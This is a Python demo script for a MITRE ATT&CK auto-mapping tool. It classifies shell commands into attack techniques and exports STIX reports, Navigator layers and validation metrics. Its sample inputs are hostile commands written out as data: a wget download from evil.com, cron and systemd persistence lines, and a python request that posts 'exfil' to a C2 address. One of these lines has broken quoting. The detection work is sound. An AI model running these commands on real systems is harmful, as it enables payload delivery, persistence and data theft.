#!/usr/bin/env python3
"""
Example usage of MITRE ATT&CK Auto-Mapper.

This script demonstrates:
1. Command parsing and technique mapping
2. Context-aware classification (I3TM extension)
3. JSON-LD report generation with STIX 2.1
4. ATT&CK Navigator layer export
5. Active learning feedback loop
6. Synthetic data generation for rare techniques
7. Validation against ground truth
"""

from mitre_auto_mapper import AutoMapper
import json


def demo_basic_mapping():
    """Demonstrate basic command-to-technique mapping."""
    print("=" * 60)
    print("DEMO 1: Basic Command Mapping")
    print("=" * 60)

    mapper = AutoMapper(domain="enterprise", active_learning=True)

    commands = [
        ("wget http://evil.com/payload.sh", {"cwd": "/tmp", "user": "www-data"}),
        ("echo '* * * * * /tmp/payload.sh' | crontab -", {"cwd": "/etc", "user": "root"}),
        ("chmod +x /tmp/payload.sh", {"cwd": "/tmp", "user": "www-data"}),
        ("systemctl enable backdoor.service", {"cwd": "/etc/systemd/system", "user": "root"}),
    ]

    for cmd, ctx in commands:
        result = mapper.map_command(cmd, ctx)
        print(f"\nCommand: {cmd}")
        print(f"Context: {ctx}")
        for mapping in result["mappings"][:3]:
            print(f"  -> {mapping.technique_id}: {mapping.technique_name} (confidence: {mapping.confidence})")


def demo_context_awareness():
    """Demonstrate context-aware classification (Paper #3 - I3TM)."""
    print("\n" + "=" * 60)
    print("DEMO 2: Context-Aware Classification (I3TM Extension)")
    print("=" * 60)

    mapper = AutoMapper(domain="enterprise")

    # Same command, different contexts -> different mappings
    command = "wget http://evil.com/payload.sh"

    contexts = [
        {"cwd": "/tmp", "user": "www-data", "note": "Web temp directory"},
        {"cwd": "/etc/cron.d", "user": "root", "note": "Cron directory"},
        {"cwd": "/etc/init.d", "user": "root", "note": "Init directory"},
        {"cwd": "/var/www/html", "user": "www-data", "note": "Web root"},
    ]

    for ctx in contexts:
        note = ctx.pop("note")
        result = mapper.map_command(command, ctx)
        top = result["mappings"][0] if result["mappings"] else None
        if top:
            print(f"\nContext: {note} ({ctx})")
            print(f"  Top mapping: {top.technique_id} - {top.technique_name}")
            print(f"  Confidence: {top.confidence}")
            print(f"  Kill Chain: {top.kill_chain_phase}")


def demo_json_ld_report():
    """Demonstrate JSON-LD report generation (STIX 2.1 compatible)."""
    print("\n" + "=" * 60)
    print("DEMO 3: JSON-LD Threat Report (STIX 2.1)")
    print("=" * 60)

    mapper = AutoMapper(domain="enterprise")

    result = mapper.map_command(
        "wget http://evil.com/payload.sh -O /etc/cron.d/update",
        {"cwd": "/etc/cron.d", "user": "root", "hostname": "web-server-01"}
    )

    report = mapper.generate_report(result, format="json-ld")

    print("\nJSON-LD Report (excerpt):")
    print(json.dumps(report, indent=2)[:1500] + "...")

    # Save report
    path = mapper.save_report(report, "threat_report", "json")
    print(f"\nReport saved to: {path}")


def demo_navigator_layer():
    """Demonstrate ATT&CK Navigator layer export."""
    print("\n" + "=" * 60)
    print("DEMO 4: ATT&CK Navigator Layer Export")
    print("=" * 60)

    mapper = AutoMapper(domain="enterprise")

    # Multi-technique scenario
    commands = [
        ("wget http://evil.com/payload.sh", {"cwd": "/tmp"}),
        ("chmod +x /tmp/payload.sh", {"cwd": "/tmp"}),
        ("echo '* * * * * /tmp/payload.sh' | crontab -", {"cwd": "/etc"}),
    ]

    all_mappings = []
    for cmd, ctx in commands:
        result = mapper.map_command(cmd, ctx)
        all_mappings.extend(result["mappings"])

    layer = mapper.report_generator.generate_navigator_layer(
        all_mappings,
        layer_name="Demo Attack Layer",
        domain="enterprise"
    )

    print(f"\nNavigator Layer: {layer['name']}")
    print(f"Domain: {layer['domain']}")
    print(f"Techniques: {len(layer['techniques'])}")

    path = mapper.save_report(layer, "navigator_layer", "json")
    print(f"Layer saved to: {path}")


def demo_active_learning():
    """Demonstrate active learning feedback loop."""
    print("\n" + "=" * 60)
    print("DEMO 5: Active Learning Feedback Loop")
    print("=" * 60)

    mapper = AutoMapper(domain="enterprise", active_learning=True)

    # Low-confidence prediction triggers feedback request
    result = mapper.map_command(
        "python3 -c 'import requests; requests.post("http://192.168.1.100/c2", data="exfil")'",
        {"cwd": "/tmp", "user": "www-data"}
    )

    print(f"\nCommand: {result['command']}")
    print(f"Needs feedback: {result['needs_feedback']}")

    for mapping in result["mappings"][:2]:
        print(f"  Predicted: {mapping.technique_id} (confidence: {mapping.confidence})")

    # Provide feedback
    if result["mappings"]:
        top = result["mappings"][0]
        feedback = mapper.provide_feedback(
            command=result["command"],
            context=result["context"],
            predicted_technique=top.technique_id,
            predicted_confidence=top.confidence,
            human_correction="T1071.001",  # Analyst confirms
            analyst_id="demo_analyst",
            notes="Confirmed: C2 over web protocols"
        )
        print(f"\nFeedback recorded: {feedback.predicted_technique} -> {feedback.human_correction}")

    # Show feedback summary
    summary = mapper.get_feedback_summary()
    if summary:
        print(f"\nFeedback Summary:")
        print(f"  Total feedback: {summary['total_feedback']}")
        print(f"  Overall accuracy: {summary['overall_accuracy']:.2%}")


def demo_synthetic_data():
    """Demonstrate synthetic data generation for rare techniques (Paper #10)."""
    print("\n" + "=" * 60)
    print("DEMO 6: Synthetic Attack Scenario Generation")
    print("=" * 60)

    mapper = AutoMapper(domain="ics")

    # Generate synthetic scenarios for rare ICS technique
    scenarios = mapper.generate_synthetic_data(
        technique_id="T0830",  # Adversary-in-the-Middle
        tactic="Collection",
        num_variants=5
    )

    print(f"\nGenerated {len(scenarios)} synthetic scenarios for T0830")

    for i, scenario in enumerate(scenarios[:3]):
        print(f"\nScenario {i+1}: {scenario.scenario_id}")
        print(f"  Difficulty: {scenario.difficulty}")
        print(f"  Steps: {len(scenario.steps)}")
        for step in scenario.steps:
            print(f"    - {step.technique_id}: {step.command[:60]}...")

    # Export to training data
    path = mapper.synthetic_generator.export_to_training_data(
        scenarios,
        "data/synthetic/t0830_training_data.json"
    )
    print(f"\nTraining data exported to: {path}")


def demo_validation():
    """Demonstrate validation against ground truth (Paper #2)."""
    print("\n" + "=" * 60)
    print("DEMO 7: Validation Against Ground Truth")
    print("=" * 60)

    mapper = AutoMapper(domain="enterprise")

    # Load ground truth and make predictions
    import json
    with open("data/ground_truth/ground_truth.json") as f:
        ground_truth = json.load(f)

    predictions = []
    for item in ground_truth:
        result = mapper.map_command(item["command"], item.get("context", {}))
        if result["mappings"]:
            top = result["mappings"][0]
            predictions.append({
                "command": item["command"],
                "technique_id": top.technique_id,
                "confidence": top.confidence,
            })

    # Validate
    validation_result = mapper.validate(
        predictions,
        ground_truth_path="data/ground_truth/ground_truth.json",
        output_dir="validation_output"
    )

    print(f"\nValidation Results:")
    print(f"  Overall Accuracy: {validation_result.overall_accuracy:.2%}")
    print(f"  Macro Precision: {validation_result.macro_precision:.4f}")
    print(f"  Macro Recall: {validation_result.macro_recall:.4f}")
    print(f"  Macro F1: {validation_result.macro_f1:.4f}")
    print(f"  ECE: {validation_result.confidence_calibration['expected_calibration_error']:.4f}")

    # Print per-technique metrics
    print(f"\nPer-Technique F1 Scores:")
    for tech, metrics in validation_result.per_technique_metrics.items():
        print(f"  {tech}: F1={metrics['f1']:.4f} (support={metrics['support']})")

    # Print report
    report = mapper.validator.generate_report(validation_result)
    print(f"\n{report[:800]}...")


if __name__ == "__main__":
    demo_basic_mapping()
    demo_context_awareness()
    demo_json_ld_report()
    demo_navigator_layer()
    demo_active_learning()
    demo_synthetic_data()
    demo_validation()

    print("\n" + "=" * 60)
    print("All demos completed successfully!")
    print("=" * 60)
